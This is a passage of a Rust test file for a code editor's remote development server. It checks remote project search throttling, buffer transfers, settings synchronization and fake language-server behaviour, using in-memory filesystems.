            project.find_or_create_worktree(path!("/code/project"), true, cx)
        })
        .await
        .expect("remote worktree should open");
    cx.run_until_parked();

    let client = project.read_with(cx, |project, cx| {
        project.remote_client().unwrap().read(cx).proto_client()
    });
    let pause_incoming = client.request(proto::Ping {});
    cx.run_until_parked();
    let received_buffers = Rc::new(RefCell::new(Vec::new()));
    let _subscription = cx.update(|cx| {
        let received_buffers = received_buffers.clone();
        let buffer_store = project.read(cx).buffer_store().clone();
        cx.subscribe(&buffer_store, move |_, event, cx| {
            if let BufferStoreEvent::BufferAdded(buffer) = event {
                received_buffers
                    .borrow_mut()
                    .push(buffer.read(cx).remote_id());
            }
        })
    });

    let shared_buffers = |cx: &mut TestAppContext| {
        headless.read_with(cx, |headless, cx| {
            let store = headless.buffer_store.read(cx);
            let mut ids = store
                .buffers()
                .filter_map(|buffer| {
                    let id = buffer.read(cx).remote_id();
                    store.is_shared(id, cx).then_some(id)
                })
                .collect::<Vec<_>>();
            ids.sort();
            ids
        })
    };
    let mut first_batch = None;
    let mut searches = Vec::new();
    for directory in 0..4 {
        let query = SearchQuery::text(
            "testing".to_string(),
            false,
            true,
            false,
            PathMatcher::new([format!("{directory}/**")], PathStyle::local()).unwrap(),
            PathMatcher::default(),
            false,
            None,
        )
        .unwrap();
        searches.push(project.update(cx, |project, cx| project.search(query, cx)));
        cx.run_until_parked();
        let shared = shared_buffers(server_cx);
        if let Some(first_batch) = &first_batch {
            assert_eq!(&shared, first_batch);
        } else {
            assert!(!shared.is_empty());
            assert!(
                shared.len() <= 64,
                "queued {} buffers without an acknowledgement",
                shared.len()
            );
            first_batch = Some(shared);
        }
        if directory >= 2 {
            searches.clear();
            cx.run_until_parked();
        }
    }

    let mut replacement = std::pin::pin!(do_search_and_assert(
        &project,
        "rust-analyzer",
        PathMatcher::new(["3/127.txt"], PathStyle::local()).unwrap(),
        false,
        &[path!("project/3/127.txt")],
        cx.clone(),
    ));
    assert!(replacement.as_mut().now_or_never().is_none());
    cx.run_until_parked();
    let mut expected_buffers = first_batch.unwrap();
    assert_eq!(shared_buffers(server_cx), expected_buffers);
    drop(pause_incoming);
    let buffers = replacement.await;
    expected_buffers.extend(
        buffers
            .iter()
            .map(|buffer| buffer.read_with(cx, |buffer, _| buffer.remote_id())),
    );
    expected_buffers.sort();
    cx.run_until_parked();
    received_buffers.borrow_mut().sort();
    assert_eq!(*received_buffers.borrow(), expected_buffers);
}

#[gpui::test]
async fn test_remote_project_search_limits_unacknowledged_bytes(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    let text = format!("needle{}", "a".repeat(64 * 1024));
    let files = (0..64)
        .map(|index| (format!("{index:03}.txt"), json!(text)))
        .collect::<serde_json::Map<_, _>>();
    fs.insert_tree(path!("/code/project"), serde_json::Value::Object(files))
        .await;
    let (project, headless) = init_test(&fs, cx, server_cx).await;
    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project"), true, cx)
        })
        .await
        .expect("remote worktree should open");
    cx.run_until_parked();

    let client = project.read_with(cx, |project, cx| {
        project.remote_client().unwrap().read(cx).proto_client()
    });
    let pause_incoming = client.request(proto::Ping {});
    cx.run_until_parked();
    let expected_paths = (0..64)
        .map(|index| format!("project{}{index:03}.txt", std::path::MAIN_SEPARATOR))
        .collect::<Vec<_>>();
    let expected_paths = expected_paths
        .iter()
        .map(String::as_str)
        .collect::<Vec<_>>();
    let mut search = std::pin::pin!(do_search_and_assert(
        &project,
        "needle",
        PathMatcher::default(),
        false,
        &expected_paths,
        cx.clone(),
    ));
    let shared_bytes = |cx: &mut TestAppContext| {
        headless.read_with(cx, |headless, cx| {
            let store = headless.buffer_store.read(cx);
            store
                .buffers()
                .filter(|buffer| store.is_shared(buffer.read(cx).remote_id(), cx))
                .map(|buffer| buffer.read(cx).len())
                .sum::<usize>()
        })
    };
    assert!(search.as_mut().now_or_never().is_none());
    cx.run_until_parked();
    let first_batch_bytes = shared_bytes(server_cx);
    let pause_second_batch = client.request(proto::Ping {});
    cx.run_until_parked();
    drop(pause_incoming);
    cx.run_until_parked();
    let second_batch_bytes = shared_bytes(server_cx) - first_batch_bytes;
    assert!(
        (text.len()..1024 * 1024 + text.len()).contains(&second_batch_bytes),
        "shared {second_batch_bytes} bytes without an acknowledgement"
    );
    drop(pause_second_batch);
    search.await;
}

#[gpui::test]
async fn test_remote_buffer_transfer_owned_by_buffer_store(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    let (project, headless) = init_test(&fs, cx, server_cx).await;
    let buffer_store = headless.read_with(server_cx, |headless, _| headless.buffer_store.clone());
    let buffer = buffer_store.update(server_cx, |store, cx| {
        store.create_local_buffer("needle", None, false, cx)
    });
    let buffer_id = buffer.read_with(server_cx, |buffer, _| buffer.remote_id());
    buffer.update(server_cx, |buffer, cx| buffer.edit([(6..6, "!")], None, cx));
    let remote_buffer = project.update(cx, |project, cx| {
        project
            .buffer_store()
            .update(cx, |store, cx| store.wait_for_remote_buffer(buffer_id, cx))
    });
    let transfer = buffer_store.update(server_cx, |store, cx| {
        store.create_buffer_for_peer(&buffer, proto::REMOTE_SERVER_PEER_ID, cx)
    });
    drop(transfer);
    server_cx.update(|_| drop(buffer));
    cx.run_until_parked();

    let remote_buffer = remote_buffer
        .now_or_never()
        .expect("the transfer should survive dropping its caller")
        .expect("the transferred buffer should load");
    remote_buffer.read_with(cx, |buffer, _| assert_eq!(buffer.text(), "needle!"));
}

#[gpui::test]
async fn test_remote_project_search_single_cpu(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "README.md": "# project 1",
                "src": {
                    "lib.rs": "fn one() -> usize { 1 }"
                }
            },
        }),
    )
    .await;

    // Simulate a single-CPU environment (e.g. a devcontainer with 1 visible CPU).
    // This causes the worker pool in project search to spawn num_cpus - 1 = 0 workers,
    // which silently drops all search channels and produces zero results.
    server_cx.executor().set_num_cpus(1);

    let (project, _) = init_test(&fs, cx, server_cx).await;

    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();

    cx.run_until_parked();

    do_search_and_assert(
        &project,
        "project",
        Default::default(),
        false,
        &[path!("project1/README.md")],
        cx.clone(),
    )
    .await;
}

#[gpui::test]
async fn test_remote_project_search_inclusion(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                "README.md": "# project 1",
            },
            "project2": {
                "README.md": "# project 2",
            },
        }),
    )
    .await;

    let (project, _) = init_test(&fs, cx, server_cx).await;

    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();

    project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project2"), true, cx)
        })
        .await
        .unwrap();

    cx.run_until_parked();

    // Case 1: Test search with path matcher limiting to only one worktree
    let path_matcher = PathMatcher::new(
        &["project1/*.md".to_owned()],
        util::paths::PathStyle::local(),
    )
    .unwrap();
    do_search_and_assert(
        &project,
        "project",
        path_matcher,
        true, // should be true in case of multiple worktrees
        &[path!("project1/README.md")],
        cx.clone(),
    )
    .await;

    // Case 2: Test search without path matcher, matching both worktrees
    do_search_and_assert(
        &project,
        "project",
        Default::default(),
        true, // should be true in case of multiple worktrees
        &[path!("project1/README.md"), path!("project2/README.md")],
        cx.clone(),
    )
    .await;
}

#[gpui::test]
async fn test_remote_project_search_reports_open_excluded_file_once(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                "aaa.rs": "fn needle_aa() {}",
                "mmm.rs": "fn needle_mm() {}",
                "zzz.rs": "fn needle_zz() {}",
            },
            "outside.rs": "fn needle_outside() {}",
        }),
    )
    .await;
    fs.insert_symlink(path!("/code/project1/linked.rs"), "../outside.rs".into())
        .await;
    fs.insert_symlink(path!("/code/project1/alias.rs"), "aaa.rs".into())
        .await;

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    server_cx.update(|cx| {
        SettingsStore::update_global(cx, |store, cx| {
            store.update_user_settings(cx, |settings| {
                settings.project.worktree.file_scan_exclusions =
                    Some(SplicingVec::from(vec!["**/mmm.rs".to_string()]));
            });
        });
    });

    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();

    let worktree_id = worktree.read_with(cx, |worktree, _| worktree.id());
    let _excluded_buffer = project
        .update(cx, |project, cx| {
            project.open_buffer((worktree_id, rel_path("mmm.rs")), cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();
    worktree.read_with(cx, |worktree, _| {
        assert_eq!(
            worktree
                .entry_for_path(rel_path("mmm.rs"))
                .map(|entry| entry.id),
            None,
            "mmm.rs must have no worktree entry for this test to be meaningful"
        );
    });

    do_search_and_assert(
        &project,
        "needle",
        Default::default(),
        false,
        &[
            path!("project1/aaa.rs"),
            path!("project1/alias.rs"),
            path!("project1/linked.rs"),
            path!("project1/mmm.rs"),
            path!("project1/zzz.rs"),
        ],
        cx.clone(),
    )
    .await;

    let query = SearchQuery::text(
        "needle",
        false,
        true,
        false,
        Default::default(),
        Default::default(),
        false,
        SearchScope::Project {
            skip_symlinks: true,
        },
    )
    .expect("valid query");
    let results = project.update(cx, |project, cx| project.search(query, cx));
    let mut paths = Vec::new();
    while let Ok(result) = results.rx.recv().await {
        if let SearchResult::Buffer { buffer, .. } = result {
            paths.push(
                buffer.read_with(cx, |buffer, cx| buffer.file().expect("file").full_path(cx)),
            );
        }
    }
    assert_eq!(
        paths,
        [
            Path::new(path!("project1/aaa.rs")),
            Path::new(path!("project1/mmm.rs")),
            Path::new(path!("project1/zzz.rs"))
        ]
    );
}

#[gpui::test]
async fn test_remote_project_search_reports_untitled_buffer_once(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                "aaa.rs": "fn needle_aa() {}",
            },
        }),
    )
    .await;

    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    let (_worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();

    let untitled_buffer = project
        .update(cx, |project, cx| project.create_buffer(None, true, cx))
        .await
        .unwrap();
    untitled_buffer.update(cx, |buffer, cx| {
        buffer.edit([(0..0, "fn needle_untitled() {}")], None, cx)
    });
    cx.run_until_parked();

    let receiver = project.update(cx, |project, cx| {
        project.search(
            SearchQuery::text(
                "needle",
                false,
                true,
                false,
                Default::default(),
                Default::default(),
                false,
                None,
            )
            .unwrap(),
            cx,
        )
    });
    let mut result_buffers = Vec::new();
    while let Ok(result) = receiver.rx.recv().await {
        match result {
            SearchResult::Buffer { buffer, .. } => result_buffers.push(buffer),
            SearchResult::LimitReached => panic!("unexpected limit"),
            SearchResult::WaitingForScan | SearchResult::Searching => {}
        }
    }
    assert_eq!(
        result_buffers
            .iter()
            .filter(|buffer| **buffer == untitled_buffer)
            .count(),
        1,
        "an untitled buffer on a remote project must be searched by the server only, \
         not once per side"
    );
    assert_eq!(result_buffers.len(), 2);
}

#[gpui::test]
async fn test_remote_settings(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        "/code",
        json!({
            "project1": {
                ".git": {},
                "README.md": "# project 1",
                "src": {
                    "lib.rs": "fn one() -> usize { 1 }"
                }
            },
        }),
    )
    .await;

    let (project, headless) = init_test(&fs, cx, server_cx).await;

    cx.update_global(|settings_store: &mut SettingsStore, cx| {
        settings_store.set_user_settings(
            r#"{
                "languages": {"Rust": {"language_servers": ["from-local-settings"]}},
                "terminal": {"shell": {"program": "client-shell"}}
            }"#,
            cx,
        )
    })
    .unwrap();

    cx.run_until_parked();

    server_cx.read(|cx| {
        assert_eq!(
            AllLanguageSettings::get_global(cx)
                .language(None, Some(&"Rust".into()), cx)
                .language_servers,
            [ConfiguredLanguageServer::new("from-local-settings")],
            "User language settings should be synchronized with the server settings"
        )
    });

    server_cx
        .update_global(|settings_store: &mut SettingsStore, cx| {
            settings_store.set_server_settings(
                r#"{
                    "languages": {"Rust": {"language_servers": ["from-server-settings"]}},
                    "terminal": {"shell": {"program": "remote-shell"}}
                }"#,
                cx,
            )
        })
        .unwrap();

    cx.run_until_parked();

    server_cx.read(|cx| {
        assert_eq!(
            AllLanguageSettings::get_global(cx)
                .language(None, Some(&"Rust".into()), cx)
                .language_servers,
            [ConfiguredLanguageServer::new("from-server-settings")],
            "Server language settings should take precedence over the user settings"
        )
    });

    let remote_client = project.read_with(cx, |project, _| project.remote_client());
    let remote_shell = if let Some(remote_client) = remote_client {
        remote_client
            .read_with(cx, |remote_client, _| {
                remote_client
                    .proto_client()
                    .request(proto::GetTerminalShell {
                        project_id: proto::REMOTE_SERVER_PROJECT_ID,
                        worktree_id: None,
                    })
            })
            .await
            .ok()
            .and_then(|response| response.shell)
            .and_then(|shell| task::shell_from_proto(shell).ok())
    } else {
        None
    };
    assert_eq!(
        remote_shell,
        Some(task::Shell::Program("remote-shell".to_string())),
        "Server terminal shell settings should take precedence over user settings"
    );

    fs.insert_tree(
        "/code/project1/.zed",
        json!({
            "settings.json": r#"
                  {
                    "languages": {"Rust":{"language_servers":["override-rust-analyzer"]}},
                    "lsp": {
                      "override-rust-analyzer": {
                        "binary": {
                          "path": "~/.cargo/bin/rust-analyzer"
                        }
                      }
                    }
                  }"#
        }),
    )
    .await;

    let worktree_id = project
        .update(cx, |project, cx| {
            project.languages().add(rust_lang());
            project.find_or_create_worktree("/code/project1", true, cx)
        })
        .await
        .unwrap()
        .0
        .read_with(cx, |worktree, _| worktree.id());

    let buffer = project
        .update(cx, |project, cx| {
            project.open_buffer((worktree_id, rel_path("src/lib.rs")), cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();

    server_cx.read(|cx| {
        let worktree_id = headless
            .read(cx)
            .worktree_store
            .read(cx)
            .worktrees()
            .next()
            .unwrap()
            .read(cx)
            .id();
        assert_eq!(
            AllLanguageSettings::get(
                Some(SettingsLocation {
                    worktree_id,
                    path: rel_path("src/lib.rs")
                }),
                cx
            )
            .language(None, Some(&"Rust".into()), cx)
            .language_servers,
            [ConfiguredLanguageServer::new("override-rust-analyzer")]
        )
    });

    cx.read(|cx| {
        assert_eq!(
            LanguageSettings::for_buffer(buffer.read(cx), cx).language_servers,
            [ConfiguredLanguageServer::new("override-rust-analyzer")]
        )
    });
}

#[gpui::test]
async fn test_remote_local_settings_survive_new_worktree(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".editorconfig": "root = true\n[*]\nindent_style = tab\ntab_width = 2\n",
                ".zed": {
                    "settings.json": r#"{"preferred_line_length": 42}"#
                },
                "src": {
                    "lib.rs": "fn one() -> usize {\n\t1\n}\n"
                }
            },
            "outside.rs": "fn two() -> usize { 2 }",
        }),
    )
    .await;

    let (project, headless) = init_test(&fs, cx, server_cx).await;
    cx.update_global(|store: &mut SettingsStore, cx| {
        for worktree_id in [1, 2] {
            store
                .set_local_settings(
                    WorktreeId::from_usize(worktree_id),
                    LocalSettingsPath::InWorktree(Arc::from(rel_path("src"))),
                    LocalSettingsKind::Settings,
                    Some(r#"{"preferred_line_length": 7}"#),
                    cx,
                )
                .unwrap();
        }
    });

    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap();
    let worktree_id = worktree.read_with(cx, |worktree, _| worktree.id());
    assert_eq!(worktree_id, WorktreeId::from_usize(1));
    let buffer = project
        .update(cx, |project, cx| {
            project.open_buffer((worktree_id, rel_path("src/lib.rs")), cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();

    let buffer_settings = |cx: &TestAppContext| {
        cx.read(|cx| {
            let settings = LanguageSettings::for_buffer(buffer.read(cx), cx);
            (
                settings.tab_size.get(),
                settings.hard_tabs,
                settings.preferred_line_length,
            )
        })
    };
    assert_eq!(buffer_settings(cx), (2, true, 42));

    let server_worktree_store =
        headless.read_with(server_cx, |headless, _| headless.worktree_store.clone());
    let (outside_worktree, _) = server_worktree_store
        .update(server_cx, |worktree_store, cx| {
            worktree_store.find_or_create_worktree(path!("/code/outside.rs"), false, cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();
    let outside_worktree_id = outside_worktree.read_with(server_cx, |worktree, _| worktree.id());
    assert_eq!(outside_worktree_id, WorktreeId::from_usize(2));

    assert_eq!(
        cx.read(|cx| {
            cx.global::<SettingsStore>()
                .local_settings(outside_worktree_id)
                .count()
        }),
        0
    );
    assert_eq!(buffer_settings(cx), (2, true, 42));
}

#[gpui::test]
async fn test_remote_lsp_data_dropped_with_buffer(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(path!("/code"), json!({ "lib.rs": "fn one() {}" }))
        .await;
    let (project, _headless) = init_test(&fs, cx, server_cx).await;
    let (worktree, _) = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code"), true, cx)
        })
        .await
        .unwrap();
    cx.executor().run_until_parked();
    let worktree_id = worktree.read_with(cx, |worktree, _| worktree.id());
    let buffer = project
        .update(cx, |project, cx| {
            project.open_buffer((worktree_id, rel_path("lib.rs")), cx)
        })
        .await
        .unwrap();
    let buffer_id = buffer.read_with(cx, |buffer, _| buffer.remote_id());
    let lsp_store = project.read_with(cx, |project, _| project.lsp_store());
    lsp_store.update(cx, |lsp_store, cx| {
        lsp_store.latest_lsp_data(&buffer, cx);
        assert!(lsp_store.current_lsp_data(buffer_id).is_some());
    });

    drop(buffer);
    cx.update(|_| {});
    cx.executor().run_until_parked();
    lsp_store.update(cx, |lsp_store, _| {
        assert!(lsp_store.current_lsp_data(buffer_id).is_none());
    });
}

#[gpui::test]
async fn test_remote_lsp(cx: &mut TestAppContext, server_cx: &mut TestAppContext) {
    cx.update(ProjectLaunchApprovals::approve_everything_for_tests);
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code"),
        json!({
            "project1": {
                ".git": {},
                "README.md": "# project 1",
                "src": {
                    "lib.rs": "fn one() -> usize { 1 }"
                }
            },
        }),
    )
    .await;

    let (project, headless) = init_test(&fs, cx, server_cx).await;

    fs.insert_tree(
        path!("/code/project1/.zed"),
        json!({
            "settings.json": r#"
          {
            "languages": {"Rust":{"language_servers":["rust-analyzer", "fake-analyzer"]}},
            "lsp": {
              "rust-analyzer": {
                "binary": {
                  "path": "~/.cargo/bin/rust-analyzer"
                }
              },
              "fake-analyzer": {
               "binary": {
                "path": "~/.cargo/bin/rust-analyzer"
               }
              }
            }
          }"#
        }),
    )
    .await;

    cx.update_entity(&project, |project, _| {
        project.languages().register_test_language(LanguageConfig {
            name: "Rust".into(),
            matcher: (LanguageMatcher {
                path_suffixes: vec!["rs".into()],
                ..Default::default()
            })
            .into(),
            ..Default::default()
        });
        project.languages().register_fake_lsp_adapter(
            "Rust",
            FakeLspAdapter {
                name: "rust-analyzer",
                capabilities: lsp::ServerCapabilities {
                    completion_provider: Some(lsp::CompletionOptions::default()),
                    rename_provider: Some(lsp::OneOf::Left(true)),
                    ..lsp::ServerCapabilities::default()
                },
                ..FakeLspAdapter::default()
            },
        );
        project.languages().register_fake_lsp_adapter(
            "Rust",
            FakeLspAdapter {
                name: "fake-analyzer",
                capabilities: lsp::ServerCapabilities {
                    completion_provider: Some(lsp::CompletionOptions::default()),
                    rename_provider: Some(lsp::OneOf::Left(true)),
                    ..lsp::ServerCapabilities::default()
                },
                ..FakeLspAdapter::default()
            },
        )
    });

    let mut fake_lsp = server_cx.update(|cx| {
        headless.read(cx).languages.register_fake_lsp_server(
            LanguageServerName("rust-analyzer".into()),
            lsp::ServerCapabilities {
                completion_provider: Some(lsp::CompletionOptions::default()),
                rename_provider: Some(lsp::OneOf::Left(true)),
                ..lsp::ServerCapabilities::default()
            },
            None,
        )
    });

    let mut fake_second_lsp = server_cx.update(|cx| {
        headless.read(cx).languages.register_fake_lsp_adapter(
            "Rust",
            FakeLspAdapter {
                name: "fake-analyzer",
                capabilities: lsp::ServerCapabilities {
                    completion_provider: Some(lsp::CompletionOptions::default()),
                    rename_provider: Some(lsp::OneOf::Left(true)),
                    ..lsp::ServerCapabilities::default()
                },
                ..FakeLspAdapter::default()
            },
        );
        headless.read(cx).languages.register_fake_lsp_server(
            LanguageServerName("fake-analyzer".into()),
            lsp::ServerCapabilities {
                completion_provider: Some(lsp::CompletionOptions::default()),
                rename_provider: Some(lsp::OneOf::Left(true)),
                ..lsp::ServerCapabilities::default()
            },
            None,
        )
    });

    cx.run_until_parked();

    let worktree_id = project
        .update(cx, |project, cx| {
            project.languages().add(rust_lang());
            project.find_or_create_worktree(path!("/code/project1"), true, cx)
        })
        .await
        .unwrap()
        .0
        .read_with(cx, |worktree, _| worktree.id());

    // Wait for the settings to synchronize
    cx.run_until_parked();

    let (buffer, _handle) = project
        .update(cx, |project, cx| {
            project.open_buffer_with_lsp((worktree_id, rel_path("src/lib.rs")), cx)
        })
        .await
        .unwrap();
    cx.run_until_parked();

    let fake_lsp = fake_lsp.next().await.unwrap();
    let fake_second_lsp = fake_second_lsp.next().await.unwrap();

    cx.read(|cx| {
        assert_eq!(
            LanguageSettings::for_buffer(buffer.read(cx), cx).language_servers,
            [
                ConfiguredLanguageServer::new("rust-analyzer"),
                ConfiguredLanguageServer::new("fake-analyzer"),
            ]
        )
    });

    let buffer_id = cx.read(|cx| {
        let buffer = buffer.read(cx);
        assert_eq!(buffer.language().unwrap().name(), "Rust");
        buffer.remote_id()
    });

    server_cx.read(|cx| {
        let buffer = headless
            .read(cx)
            .buffer_store
            .read(cx)
            .get(buffer_id)
            .unwrap();

        assert_eq!(buffer.read(cx).language().unwrap().name(), "Rust");
    });

    server_cx.read(|cx| {
        let lsp_store = headless.read(cx).lsp_store.read(cx);
        assert_eq!(lsp_store.as_local().unwrap().language_servers.len(), 2);
    });

    fake_lsp.set_request_handler::<lsp::request::Completion, _, _>(|_, _| async move {
        Ok(Some(CompletionResponse::Array(vec![lsp::CompletionItem {
            label: "boop".to_string(),
            ..Default::default()
        }])))
    });

    fake_second_lsp.set_request_handler::<lsp::request::Completion, _, _>(|_, _| async move {
        Ok(Some(CompletionResponse::Array(vec![lsp::CompletionItem {
            label: "beep".to_string(),
            ..Default::default()
        }])))
    });

    let result = project
        .update(cx, |project, cx| {
            project.completions(
                &buffer,
                0,
                CompletionContext {
                    trigger_kind: CompletionTriggerKind::INVOKED,
                    trigger_character: None,
                },
                cx,
            )
        })
        .await
        .unwrap();

    assert_eq!(
        result
            .into_iter()
            .flat_map(|response| response.completions)
            .map(|c| c.label.text)
            .collect::<Vec<_>>(),
        vec!["boop".to_string(), "beep".to_string()]
    );

    fake_lsp.set_request_handler::<lsp::request::Rename, _, _>(|_, _| async move {
        Ok(Some(lsp::WorkspaceEdit {
            changes: Some(
                [(
                    lsp::Uri::from_file_path(path!("/code/project1/src/lib.rs")).unwrap(),
                    vec![lsp::TextEdit::new(
                        lsp::Range::new(lsp::Position::new(0, 3), lsp::Position::new(0, 6)),
                        "two".to_string(),
                    )],
                )]
                .into_iter()
                .collect(),
            ),
            ..Default::default()
        }))
    });

    project
        .update(cx, |project, cx| {
            project.perform_rename(buffer.clone(), 3, "two".to_string(), None, cx)
        })
        .await
        .unwrap();

    cx.run_until_parked();
    buffer.update(cx, |buffer, _| {
        assert_eq!(buffer.text(), "fn two() -> usize { 1 }")
    })
}

#[gpui::test]
async fn test_remote_definition_outside_the_worktree(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code/project"),
        json!({ "lib.rs": "fn main() { puts(); }" }),
    )
    .await;
    fs.insert_tree(
        path!("/usr/include"),
        json!({ "stdio.rs": "// header\nfn puts() {}\n" }),
    )
    .await;
    let (project, headless) = init_test(&fs, cx, server_cx).await;
    let capabilities = lsp::ServerCapabilities {
        definition_provider: Some(lsp::OneOf::Left(true)),
        ..lsp::ServerCapabilities::default()
    };
    project.update(cx, |project, _| {
        project.languages().add(rust_lang());
        project.languages().register_fake_lsp_adapter(
            "Rust",
            FakeLspAdapter {
                name: "rust-analyzer",
                capabilities: capabilities.clone(),
                ..FakeLspAdapter::default()
            },
        );
    });
    let mut fake_servers = server_cx.update(|cx| {
        headless.read(cx).languages.register_fake_lsp_server(
            LanguageServerName(SharedString::from("rust-analyzer")),
            capabilities,
            Some(Box::new(|fake_server| {
                fake_server.set_request_handler::<lsp::request::GotoDefinition, _, _>(
                    |_, _| async move {
                        Ok(Some(lsp::GotoDefinitionResponse::Scalar(
                            lsp::Location::new(
                                lsp::Uri::from_file_path(path!("/usr/include/stdio.rs"))
                                    .expect("absolute path"),
                                lsp::Range::new(lsp::Position::new(1, 3), lsp::Position::new(1, 7)),
                            ),
                        )))
                    },
                );
            })),
        )
    });
    let worktree_id = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project"), true, cx)
        })
        .await
        .expect("worktree should open")
        .0
        .read_with(cx, |worktree, _| worktree.id());
    let (buffer, _handle) = project
        .update(cx, |project, cx| {
            project.open_buffer_with_lsp((worktree_id, rel_path("lib.rs")), cx)
        })
        .await
        .expect("buffer should open with LSP");
    fake_servers.next().await.expect("LSP should start");
    cx.run_until_parked();

    let definitions = project
        .update(cx, |project, cx| project.definitions(&buffer, 13, cx))
        .await
        .expect("definitions should resolve")
        .expect("the server should answer");
    cx.run_until_parked();

    assert_eq!(
        definitions.len(),
        1,
        "the definition outside the worktree was dropped"
    );
    cx.update(|cx| {
        let target = &definitions[0].target;
        let target_buffer = target.buffer.read(cx);
        assert_eq!(target_buffer.text(), "// header\nfn puts() {}\n");
        assert_eq!(target.range.to_offset(target_buffer), 13..17);
        let file = target_buffer.file().expect("the target buffer has a file");
        assert_eq!(
            file.full_path(cx),
            PathBuf::from(path!("/usr/include/stdio.rs"))
        );
    });
}

/// Opens `file` of the host's folder `/code/project`, with `tree` at `/code`, in an editor and
/// says whether the folder was noted as having no compile commands for clangd.
async fn compile_commands_noted(
    tree: serde_json::Value,
    file: &str,
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) -> bool {
    cx.update(|cx| {
        let settings_store = SettingsStore::test(cx);
        cx.set_global(settings_store);
        theme_settings::init(theme::LoadThemes::JustBase, cx);
        release_channel::init(semver::Version::new(0, 0, 0), cx);
        editor::init(cx);
        language_tools::compile_commands_notification::init(cx);
    });
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(path!("/code"), tree).await;
    let (project, headless) = init_test(&fs, cx, server_cx).await;
    project.update(cx, |project, _| {
        project.languages().register_test_language(LanguageConfig {
            name: "C".into(),
            matcher: (LanguageMatcher {
                path_suffixes: vec!["c".into()],
                ..Default::default()
            })
            .into(),
            ..Default::default()
        });
        project.languages().register_fake_lsp_adapter(
            "C",
            FakeLspAdapter {
                name: "clangd",
                ..FakeLspAdapter::default()
            },
        );
    });
    // Otherwise the host would look for the real clangd.
    server_cx.update(|cx| {
        headless.read(cx).languages.register_fake_lsp_server(
            LanguageServerName("clangd".into()),
            lsp::ServerCapabilities::default(),
            None,
        )
    });
    let worktree_id = project
        .update(cx, |project, cx| {
            project.find_or_create_worktree(path!("/code/project"), true, cx)
        })
        .await
        .expect("worktree should open")
        .0
        .read_with(cx, |worktree, _| worktree.id());
    let buffer = project
        .update(cx, |project, cx| {
            project.open_buffer((worktree_id, rel_path(file)), cx)
        })
        .await
        .expect("the file opens");
    cx.run_until_parked();

    let cx = cx.add_empty_window();
    let workspace = cx.new_window_entity(|window, cx| {
        workspace::Workspace::test_new(project.clone(), window, cx)
    });
    let editor = cx.new_window_entity(|window, cx| {
        Editor::for_buffer(buffer, Some(project.clone()), window, cx)
    });
    workspace.update_in(cx, |workspace, window, cx| {
        workspace.add_item_to_active_pane(Box::new(editor), None, true, window, cx);
    });
    cx.run_until_parked();

    workspace.read_with(cx, |workspace, _| {
        workspace.has_notification(
            &language_tools::compile_commands_notification::notification_id(worktree_id),
        )
    })
}

#[gpui::test]
async fn test_remote_c_file_without_compile_commands_is_noted(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    assert!(
        compile_commands_noted(
            json!({ "project": { "src": { "main.c": "int main(void) { return 0; }\n" } } }),
            "src/main.c",
            cx,
            server_cx,
        )
        .await
    );
}

#[gpui::test]
async fn test_remote_compile_commands_outside_the_folder_are_found(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    assert!(
        !compile_commands_noted(
            json!({
                "compile_commands.json": "[]",
                "project": { "src": { "main.c": "int main(void) { return 0; }\n" } },
            }),
            "src/main.c",
            cx,
            server_cx,
        )
        .await,
        "the host is asked about what its folder's snapshot leaves out"
    );
}

#[gpui::test]
async fn test_remote_completions_with_concurrent_edit(
    cx: &mut TestAppContext,
    server_cx: &mut TestAppContext,
) {
    let fs = FakeFs::new(server_cx.executor());
    fs.insert_tree(
        path!("/code/project"),
